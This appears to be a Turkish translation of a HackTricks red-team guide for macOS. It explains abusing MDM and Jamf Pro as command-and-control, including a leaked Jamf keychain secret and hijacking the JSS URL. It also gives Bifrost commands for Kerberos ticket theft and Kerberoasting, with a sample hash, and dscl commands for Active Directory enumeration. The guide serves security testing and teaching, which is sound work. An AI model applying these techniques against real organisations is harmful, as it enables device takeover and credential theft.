# <span class="translation-source-anchor" id="macos-red-teaming"></span>macOS Red Team Operasyonları

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="abusing-mdms"></span>MDM’leri Kötüye Kullanma

- JAMF Pro: `jamf checkJSSConnection`
- Kandji

Yönetim platformuna erişmek için **yönetici kimlik bilgilerini ele geçirmeyi** başarırsanız, kötü amaçlı yazılımınızı makinelere dağıtarak **potansiyel olarak tüm bilgisayarları ele geçirebilirsiniz** .

MacOS ortamlarında red team çalışmaları için MDM’lerin nasıl çalıştığını anlamanız şiddetle tavsiye edilir:


{{#ref}}
macos-mdm/
{{#endref}}

### <span class="translation-source-anchor" id="using-mdm-as-a-c2"></span>MDM’yi C2 olarak kullanma

Bir MDM; profilleri yükleme, sorgulama veya kaldırma, uygulama yükleme, yerel yönetici hesapları oluşturma, ürün yazılımı parolası belirleme, FileVault anahtarını değiştirme iznine sahip olur...

Kendi MDM’nizi çalıştırmak için **CSR’nizin bir tedarikçi tarafından imzalanması gerekir**; bunu [**https://mdmcert.download/**](https://mdmcert.download/) yoluyla edinmeye çalışabilirsiniz. Apple aygıtları için kendi MDM’nizi çalıştırmak üzere [**MicroMDM**](https://github.com/micromdm/micromdm) kullanabilirsiniz.

MDM’ye kaydolmak, yönetim sunucusunun TLS sertifikasını otomatik olarak güvenilir bir CA hâline **getirmez** veya uygulama imzalama kimliği sağlamaz. Sunucu özel bir CA kullanıyorsa, kök ve ara sertifikaları kayıt profiliyle veya ayrı bir güven profiliyle sağlamanız gerekir. MDM kimlik doğrulaması için kullanılan istemci kimliği farklı bir sertifikadır.<sup>[[7]](#references)</sup>

İndirilen bir MDM kayıt profili (`.mobileconfig`) açılmalı ve **Sistem Ayarları → Genel → Aygıt Yönetimi** bölümünde onaylanmalıdır. Profili kök ayrıcalıklarıyla yüklenen bir `.pkg` dosyasına veya Safari’de açılan bir ZIP’e koymak, güncel bir Mac’i sessizce kaydetmez. Bkz. [yapılandırma profili davranışı](../macos-auto-start-locations.md#configuration-profiles-mobileconfig).<sup>[[8]](#references)</sup>

Kurulum Yardımcısı sırasında Otomatik Aygıt Kaydı ayrı bir süreçtir. Farklı ön koşulları için bkz. [başka bir kuruluşa ait aygıtın yetkisiz kaydı](macos-mdm/enrolling-devices-in-other-organisations.md).<sup>[[9]](#references)</sup>

**Mythic ajanı Orthrus** bu tekniği kullanır.

### <span class="translation-source-anchor" id="deploying-a-package-through-a-controlled-mdm"></span>Kontrol edilen bir MDM aracılığıyla paket dağıtma

**macOS 26 veya sonraki bir sürümünü çalıştıran denetimli bir Mac’te**, MDM hizmetinin kontrolü, sistem kapsamına bir `com.apple.configuration.package` bildirimi eklenmesini sağlar.<sup>[[10]](#references)</sup> Paket, aygıtın doğrulayabileceği bir imzaya sahip olmalıdır, ancak uygulamasının ayrı bir Developer ID imzasına sahip olması gerekmez: Gatekeeper, aygıt yönetimi aracılığıyla yüklenen uygulamaları denetlemez.<sup>[[11]](#references)</sup> Güvenilir bir sunucu TLS sertifikası tek başına, gerekli paket imzası için gereken özel anahtarı veya imzalama yetkisini operatöre sağlamaz.<sup>[[11]](#references)[[12]](#references)</sup>

İmzalı bir test paketi oluşturun, özetini hesaplayın ve hem paketi hem de `ManifestURL` plist dosyasını HTTPS üzerinden yayımlayın. Manifestte, URL’si ve SHA-256 değeri bulunan bir `software-package` öğesi ile benzersiz bir `bundle-identifier` ve `bundle-version` bulunmalıdır.<sup>[[11]](#references)</sup> Ardından, manifest URL’sini içeren ve `InstallBehavior.Install` değeri `Required` olarak ayarlanmış bir paket bildirimi gönderin; yükleme veya hatalar için `package.list` durum öğesini kontrol edin.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
pkgbuild --component ./Test.app --install-location /Applications --sign "Package Signing Certificate" ./Test.pkg
shasum -a 256 ./Test.pkg
```

MDM hizmeti aracılığıyla gönderilen, gerekli en az kurulum bildirimine bir örnek (URL'yi ve her iki UUID'yi değiştirin).<sup>[[10]](#references)</sup>

```json
{
  "Type": "com.apple.configuration.package",
  "Identifier": "11111111-1111-4111-8111-111111111111",
  "ServerToken": "22222222-2222-4222-8222-222222222222",
  "Payload": {
    "ManifestURL": "https://mdm.example.org/TestPackage.plist",
    "InstallBehavior": {"Install": "Required"}
  }
}
```

### <span class="translation-source-anchor" id="abusing-jamf-pro"></span>JAMF PRO'yu Kötüye Kullanma

JAMF, **özel betikleri** (sistem yöneticisi tarafından geliştirilen betikler), **yerel yükleri** (yerel hesap oluşturma, EFI parolasını ayarlama, dosya/süreç izleme...) ve **MDM** 'yi (cihaz yapılandırmaları, cihaz sertifikaları...) çalıştırabilir.<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="jamf-self-enrolment"></span>JAMF kendi kendine kayıt

`https://<company-name>.jamfcloud.com/enroll/` gibi bir sayfaya giderek **kendi kendine kaydın etkin olup olmadığını** kontrol edin. Etkinse **erişim için kimlik bilgileri isteyebilir**.

Parola püskürtme saldırısı gerçekleştirmek için [**JamfSniper.py**](https://github.com/WithSecureLabs/Jamf-Attack-Toolkit/blob/master/JamfSniper.py) betiğini kullanabilirsiniz.

Ayrıca, geçerli kimlik bilgilerini bulduktan sonra aşağıdaki formu kullanarak diğer kullanıcı adlarına kaba kuvvet saldırısı uygulayabilirsiniz:

![JAMF PRO'yu Kötüye Kullanma - JAMF kendi kendine kayıt: Ayrıca, geçerli kimlik bilgilerini bulduktan sonra aşağıdaki formu kullanarak diğer kullanıcı adlarına kaba kuvvet saldırısı uygulayabilirsiniz](<../../images/image (107).png>)

#### <span class="translation-source-anchor" id="jamf-device-authentication"></span>JAMF cihaz kimlik doğrulaması

<figure><img src="../../images/image (167).png" alt=""><figcaption></figcaption></figure>

**`jamf`** ikilisi, anahtar zincirini açmak için gereken gizli bilgiyi içeriyordu. Bu bilgi, keşfedildiği sırada herkesle **paylaşılıyordu** ve şöyleydi: **`jk23ucnq91jfu9aj`**.<sup>[[5]](#references)</sup>\
Ayrıca jamf, **LaunchDaemon** olarak **`/Library/LaunchAgents/com.jamf.management.agent.plist`** içinde **kalıcılık sağlar**

#### <span class="translation-source-anchor" id="jamf-device-takeover"></span>JAMF cihazının ele geçirilmesi

**JSS** (Jamf Software Server) **URL** 'si, **`jamf`** tarafından kullanılmak üzere şurada bulunur: **`/Library/Preferences/com.jamfsoftware.jamf.plist`**.\
Bu dosya temel olarak URL'yi içerir:

```bash
plutil -convert xml1 -o - /Library/Preferences/com.jamfsoftware.jamf.plist

[...]
	<key>is_virtual_machine</key>
	<false/>
	<key>jss_url</key>
	<string>https://subdomain-company.jamfcloud.com/</string>
	<key>last_management_framework_change_id</key>
	<integer>4</integer>
[...]
```

Böylece bir saldırgan, yüklendiğinde **bu dosyanın üzerine yazan** ve **URL'yi bir Typhon aracısındaki Mythic C2 dinleyicisine** ayarlayarak JAMF'yi C2 olarak kötüye kullanmayı mümkün kılan kötü amaçlı bir paket (`pkg`) bırakabilir.

```bash
# After changing the URL you could wait for it to be reloaded or execute:
sudo jamf policy -id 0

# TODO: There is an ID, maybe it's possible to have the real jamf connection and another one to the C2
```

#### <span class="translation-source-anchor" id="jamf-impersonation"></span>JAMF kimliğine bürünme

Bir cihaz ile JMF arasındaki **iletişimi taklit etmek** için şunlara ihtiyacınız vardır:

- Cihazın **UUID** 'si: `ioreg -d2 -c IOPlatformExpertDevice | awk -F" '/IOPlatformUUID/{print $(NF-1)}'`
- Cihaz sertifikasını içeren şu konumdaki **JAMF anahtar zinciri** : `/Library/Application\ Support/Jamf/JAMF.keychain`

Bu bilgilerle, **SIP devre dışı** olacak şekilde, donanımın **çalınmış** **UUID** 'sini kullanarak bir **VM oluşturun** , **JAMF anahtar zincirini** yerleştirin, Jamf **aracısına** **hook** ekleyin ve bilgilerini çalın.

#### <span class="translation-source-anchor" id="secrets-stealing"></span>Gizli bilgilerin çalınması

<figure><img src="../../images/image (1025).png" alt=""><figcaption><p>a</p></figcaption></figure>

Ayrıca, yöneticilerin Jamf aracılığıyla çalıştırmak isteyebileceği **özel betikler** için `/Library/Application Support/Jamf/tmp/` konumunu izleyebilirsiniz; bu betikler buraya **yerleştirilir, çalıştırılır ve kaldırılır**. Bu betikler **kimlik bilgileri içerebilir**.

Ancak, **kimlik bilgileri** bu betiklere **parametre** olarak aktarılabilir; bu nedenle `ps aux | grep -i jamf` komutunu (root olmasanız bile) izlemeniz gerekir.

[**JamfExplorer.py**](https://github.com/WithSecureLabs/Jamf-Attack-Toolkit/blob/master/JamfExplorer.py) betiği, yeni dosyaların eklenmesini ve yeni işlem bağımsız değişkenlerini dinleyebilir.

### <span class="translation-source-anchor" id="macos-remote-access"></span>macOS Uzaktan Erişim

Ayrıca **MacOS**’un "özel" **ağ** **protokolleri** hakkında:


{{#ref}}
../macos-security-and-privilege-escalation/macos-protocols.md
{{#endref}}

## Active Directory

Bazı durumlarda **MacOS bilgisayarının bir AD'ye bağlı** olduğunu görebilirsiniz. Bu senaryoda, alışık olduğunuz şekilde Active Directory'yi **numaralandırmayı** denemelisiniz. Aşağıdaki sayfalardan **yardım** alın:


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}


{{#ref}}
../../windows-hardening/active-directory-methodology/
{{#endref}}


{{#ref}}
../../network-services-pentesting/pentesting-kerberos-88/
{{#endref}}

Size yardımcı olabilecek bazı **yerel MacOS araçları** arasında `dscl` de bulunur:

```bash
dscl "/Active Directory/[Domain]/All Domains" ls /
```

Ayrıca AD'yi otomatik olarak numaralandırmak ve Kerberos ile çalışmak için hazırlanmış bazı MacOS araçları da vardır:

- [**Machound**](https://github.com/XMCyber/MacHound): MacHound, MacOS ana bilgisayarlarındaki Active Directory ilişkilerinin toplanmasını ve içe aktarılmasını sağlayan, Bloodhound denetim aracının bir uzantısıdır.<sup>[[2]](#references)</sup>
- [**Bifrost**](https://github.com/its-a-feature/bifrost): Bifrost, macOS'te Heimdal krb5 API'leriyle etkileşim kurmak için tasarlanmış bir Objective-C projesidir. Projenin amacı, hedefte başka bir çerçeve veya paket gerektirmeden yerel API'leri kullanarak macOS aygıtlarında Kerberos güvenlik testlerini iyileştirmektir.
- [**Orchard**](https://github.com/its-a-feature/Orchard): Active Directory numaralandırması için JavaScript for Automation (JXA) aracı.

### <span class="translation-source-anchor" id="domain-information"></span>Etki Alanı Bilgileri

```bash
echo show com.apple.opendirectoryd.ActiveDirectory | scutil
```

### <span class="translation-source-anchor" id="users"></span>Kullanıcılar

Üç tür MacOS kullanıcısı vardır:

- **Yerel Kullanıcılar** — Yerel OpenDirectory hizmeti tarafından yönetilirler ve Active Directory'ye hiçbir şekilde bağlı değildirler.
- **Ağ Kullanıcıları** — Kimlik doğrulaması için DC sunucusuna bağlanması gereken geçici Active Directory kullanıcılarıdır.
- **Mobil Kullanıcılar** — Kimlik bilgileri ve dosyaları için yerel yedeği bulunan Active Directory kullanıcılarıdır.

Kullanıcılar ve gruplar hakkındaki yerel bilgiler _/var/db/dslocal/nodes/Default._ klasöründe saklanır.\
Örneğin, _mark_ adlı kullanıcıya ait bilgiler _/var/db/dslocal/nodes/Default/users/mark.plist_ konumunda, _admin_ grubuna ait bilgiler ise _/var/db/dslocal/nodes/Default/groups/admin.plist_ konumunda saklanır.

HasSession ve AdminTo kenarlarının yanı sıra **MacHound, Bloodhound veritabanına üç yeni kenar ekler** :<sup>[[2]](#references)</sup>

- **CanSSH** - ana makineye SSH ile bağlanmasına izin verilen varlık
- **CanVNC** - ana makineye VNC ile bağlanmasına izin verilen varlık
- **CanAE** - ana makinede AppleEvent betiklerini yürütmesine izin verilen varlık

```bash
#User enumeration
dscl . ls /Users
dscl . read /Users/[username]
dscl "/Active Directory/TEST/All Domains" ls /Users
dscl "/Active Directory/TEST/All Domains" read /Users/[username]
dscacheutil -q user

#Computer enumeration
dscl "/Active Directory/TEST/All Domains" ls /Computers
dscl "/Active Directory/TEST/All Domains" read "/Computers/[compname]$"

#Group enumeration
dscl . ls /Groups
dscl . read "/Groups/[groupname]"
dscl "/Active Directory/TEST/All Domains" ls /Groups
dscl "/Active Directory/TEST/All Domains" read "/Groups/[groupname]"

#Domain Information
dsconfigad -show
```

Daha fazla bilgi: [https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/](https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/)<sup>[[3]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="computer-password"></span>Computer$ parolası

Parolaları şu yöntemle alın:

```bash
bifrost --action askhash --username [name] --password [password] --domain [domain]
```

**`Computer$`** parolasına System anahtar zincirinden erişmek mümkündür.

### <span class="translation-source-anchor" id="over-pass-the-hash"></span>Hash Üzerinden Geçiş

Belirli bir kullanıcı ve hizmet için TGT alın:

```bash
bifrost --action asktgt --username [user] --domain [domain.com] \
       --hash [hash] --enctype [enctype] --keytab [/path/to/keytab]
```

TGT alındıktan sonra şu komutla mevcut oturuma enjekte edilebilir:

```bash
bifrost --action asktgt --username test_lab_admin \
       --hash CF59D3256B62EE655F6430B0F80701EE05A0885B8B52E9C2480154AFA62E78 \
       --enctype aes256 --domain test.lab.local
```

### Kerberoasting

```bash
bifrost --action asktgs --spn [service] --domain [domain.com] \
       --username [user] --hash [hash] --enctype [enctype]
```

Alınan hizmet biletleriyle diğer bilgisayarlardaki paylaşımlara erişmeyi deneyebilirsiniz:

```bash
smbutil view //computer.fqdn
mount -t smbfs //server/folder /local/mount/point
```

## <span class="translation-source-anchor" id="accessing-the-keychain"></span>Anahtarlığa erişim

Anahtar zinciri büyük olasılıkla, bir istem oluşturulmadan erişildiğinde kırmızı takım çalışmasını ilerletmeye yardımcı olabilecek hassas bilgiler içerir:


{{#ref}}
macos-keychain.md
{{#endref}}

## <span class="translation-source-anchor" id="external-services"></span>Harici Hizmetler

MacOS Kırmızı Takım çalışmaları, genellikle **MacOS doğrudan çeşitli harici platformlarla tümleşik olduğundan** standart Windows Kırmızı Takım çalışmalarından farklıdır. MacOS'un yaygın bir yapılandırması, bilgisayara **OneLogin ile eşitlenen kimlik bilgilerini kullanarak erişmek ve OneLogin üzerinden çeşitli harici hizmetlere** (github, aws gibi...) erişmektir.

## <span class="translation-source-anchor" id="misc-red-team-techniques"></span>Çeşitli Kırmızı Takım teknikleri

### Safari

Safari'de bir dosya indirildiğinde, "güvenli" bir dosyaysa **otomatik olarak açılır**. Örneğin, **bir zip dosyası indirirseniz**, dosya otomatik olarak açılır:<sup>[[1]](#references)</sup>

<figure><img src="../../images/image (226).png" alt=""><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Gone Apple Pickin': 2021'de macOS Ortamlarında Kırmızı Takım Çalışması - Cedric Owens (DEF CON 29)](https://www.youtube.com/watch?v=IiMladUbL6E)
- [2] [MacHound'u Tanıtıyoruz: macOS Active Directory Tabanlı Saldırılara Bir Çözüm](https://medium.com/xm-cyber/introducing-machound-a-solution-to-macos-active-directory-based-attacks-2a425f0a22b6)
- [3] [its-a-feature - Etki Alanı Numaralandırma Komutları (dscl / net / ldapsearch eşdeğerleri)](https://gist.github.com/its-a-feature/1a34f597fb30985a2742bb16116e74e0)
- [4] [Karanlık Tarafa Gelin, Elmalarımız Var: macOS Yönetimini Kötüye Dönüştürmek](https://www.youtube.com/watch?v=pOQOh07eMxY)
- [5] [OBTS v3.0: "Jamf Yapılandırmalarına Saldırganın Bakış Açısı" - Luke Roberts / Calum Hall](https://www.youtube.com/watch?v=ju1IYWUv4ZA)
- [6] [Mac ile Active Directory Keşfi - its-a-feature](https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/)
- [7] [Apple — Aygıt yönetimi hizmetleri ve aygıtlar için sertifikaları yönetme](https://developer.apple.com/documentation/devicemanagement/managing-certificates-for-device-management-services-and-devices)
- [8] [Apple — Mac’te yapılandırma profillerini kullanma](https://support.apple.com/en-gb/guide/mac-help/mh35561/mac)
- [9] [Apple — Aygıt yönetimi kayıt profillerini dağıtma](https://developer.apple.com/documentation/devicemanagement/deploying-device-management-enrollment-profiles)
- [10] [Apple — Paket bildirimi](https://developer.apple.com/documentation/devicemanagement/package)
- [11] [Apple — Paketleri yükleme](https://developer.apple.com/documentation/devicemanagement/installing-packages)
- [12] [Apple — Kimlikler](https://developer.apple.com/documentation/security/identities)
{{#include ../../banners/hacktricks-training.md}}
